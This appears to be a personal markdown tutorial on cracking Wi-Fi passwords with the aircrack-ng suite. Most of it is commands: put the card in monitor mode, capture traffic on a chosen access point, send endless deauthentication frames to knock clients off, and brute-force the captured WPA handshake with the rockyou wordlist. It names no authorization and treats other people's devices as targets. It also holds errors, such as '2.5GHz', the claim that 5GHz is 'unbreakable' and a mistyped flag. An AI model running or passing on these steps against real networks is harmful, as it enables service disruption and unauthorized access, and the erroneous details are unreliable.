## (new) Apr 21, 2025
Found a better way, so follow this and forget 5GHz. 5GHz is unbreakable. Target 2.5GHz.

Run this first `--band bg` is for targetting 2.4GHz.
```sh
sudo airodump-ng wlan0mon --band bg
```

Narrow the channel if you see one that shows more connections than others. Make sure `Data` has to have value, a lot more than 0, and the lower the `PWR` (e.g., pick -23, not -88) is, the better. In this example, we're pinning the channel `11`.
```sh
sudo airodump-ng -c 11 -w mytest -d {BSSID_OF_AP} wlan0mon
```

Then if you see STATIONs, kill it:
```sh
sudo aireplay-ng --deauth 0 -a {BSSID_OF_AP} -c {BSSID_OF_CLIENT (STATION)} wlan0mon
```
Done. You'll see values for `eapol` in the `cap` file.

Open the file with wireshark then filter the packet using `eapol`by entering it in the filter input. You should see something.

```sh
wireshark mytest-01.cap
```
Then
```sh
sudo aircrack-ng mytest.cap -w /usr/share/wordlist/rockyou.txt
```
🤞🤞🤞

---


If you find one, grab the BSSID (MAC address of AP), then run this in a new split window.
```sh
```sh
sudo airodump-ng wlan0mon --bang bg
```


## Troubleshoot

```sh
wlan0mon is on channel 2, but the AP uses channel 11
```

hint: https://forum.aircrack-ng.org/index.php?topic=2114.0

## Steps

Check interfaces.
```sh
iwconfig
```

If you see `Mode:Managed`, switch it to Monitor mode.
```sh
sudo airmon-ng start wlan0
```

List available network. The previous command would change the interface from `wlan0` to `wlan0mon`.
```sh
sudo airodump-ng wlan0mon
```

Choose a network BSSID from the list (e.g. BE:FB:E4:24:69:7B).

Now we want to find out the devices currently connecting to the network.

```sh
sudo airodump-ng -c 6 -w MyTest -d BE:FB:E4:24:69:7B wlan0mon
```
- -c: channel
- -w: dump filename prefix (airodump dumps several files)
- -d: network device MAC address (BSSID)

_Note: the command above dumps several files at the current directory. You may want to choose where you run the program._

Then, you will probably see only the network device. Wait for other devices appear under STATION.

But if nothing appears for the STATION, it's possible no devices are connected to the network.

If you find one, grab the MAC address. We'll start deauthentication.

```sh
sudo aireplay-ng --deauth 0 -a BE:FB:E4:24:69:7B -c 86:40:CB:D5:FA:30 wlan0mon
```
- --deauth 0: Sends infinite deauthentication frames. 100: sends 100 frames.
- -a: Specifies the MAC address of the target access point.
- -c: Specifies the MAC address of the client (optional; if omitted, all connected clients will be targeted).

If you run without specifying the client MAC address (for -c flag), deauth applies to all clients.

---

The target device starts disconnecting. Wait for the device owner tries to reconnect to the network.

---
Let's check the dump files. If handshake occurred between target device and network device, the program should dump a `cap` file.

Open it with Wireshark.

```sh
Wireshark MyTest-04.cap
```
There could be a tons of data. They don't look to make sense, you can browse, filter the list with `eapol`*. We'll try to extract the password from this.

* _EAPOL (Extensible Authentication Protocol over LAN) is a network protocol that allows devices to authenticate when connecting to a network. It's part of the IEEE 802.1x standard and is used for access control in wired and wireless networks._

Now you need a wordlist or some sort: A text file that contains all popular passwords. We'll brute force the cap file with it.

```sh
sudo aircrack-ng MyTest-04.cap -w myWordList.txt
```
(Boom)